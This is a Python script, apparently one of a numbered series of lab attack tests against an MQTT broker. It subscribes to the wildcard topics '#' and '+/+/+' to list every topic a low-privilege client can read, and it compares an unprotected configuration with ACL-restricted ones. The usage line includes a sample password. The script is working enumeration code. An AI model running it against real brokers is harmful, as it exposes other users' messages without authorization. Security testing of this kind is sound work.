#!/usr/bin/env python3
"""ATTACK 4 - Unauthorized wildcard subscribe (topic enumeration).

Threat: a low-privilege (or anonymous) client subscribes to '#' or '+' to
read topics it should never see. On C0 this leaks the whole tree. On C1+
the ACL should restrict each user to its own topics.

Expected:  C0 -> '#' returns everything.
           C1 -> ACL allows only the user's own topics; '#' yields nothing
                 outside them (broker silently drops disallowed subscribes).

Usage:  USER_=dashboard PASS_=DashRead123 python3 04_wildcard_abuse.py
"""
import os
import time
from common import make_client, HOST, PORT, target_str

seen = set()


def on_connect(c, u, flags, rc, props=None):
    rcv = int(rc.value if hasattr(rc, "value") else rc)
    print(f"[wildcard] connect rc={rcv}")
    if rcv == 0:
        for pat in ("#", "+/+/+"):
            c.subscribe(pat, qos=0)


def on_message(c, u, msg):
    if msg.topic not in seen:
        seen.add(msg.topic)
        print(f"[wildcard] leaked topic: {msg.topic}")


def main():
    user = os.environ.get("USER_")
    pw = os.environ.get("PASS_")
    print(f"[wildcard] target {target_str()} as user={user!r}")
    c = make_client("wildcard", user, pw)
    c.on_connect = on_connect
    c.on_message = on_message
    try:
        c.connect(HOST, PORT, 60)
    except Exception as e:
        print(f"[wildcard] connect FAILED: {e}")
        return
    c.loop_start()
    time.sleep(6)
    c.loop_stop()
    print(f"[wildcard] RESULT: {len(seen)} distinct topics visible")


if __name__ == "__main__":
    main()
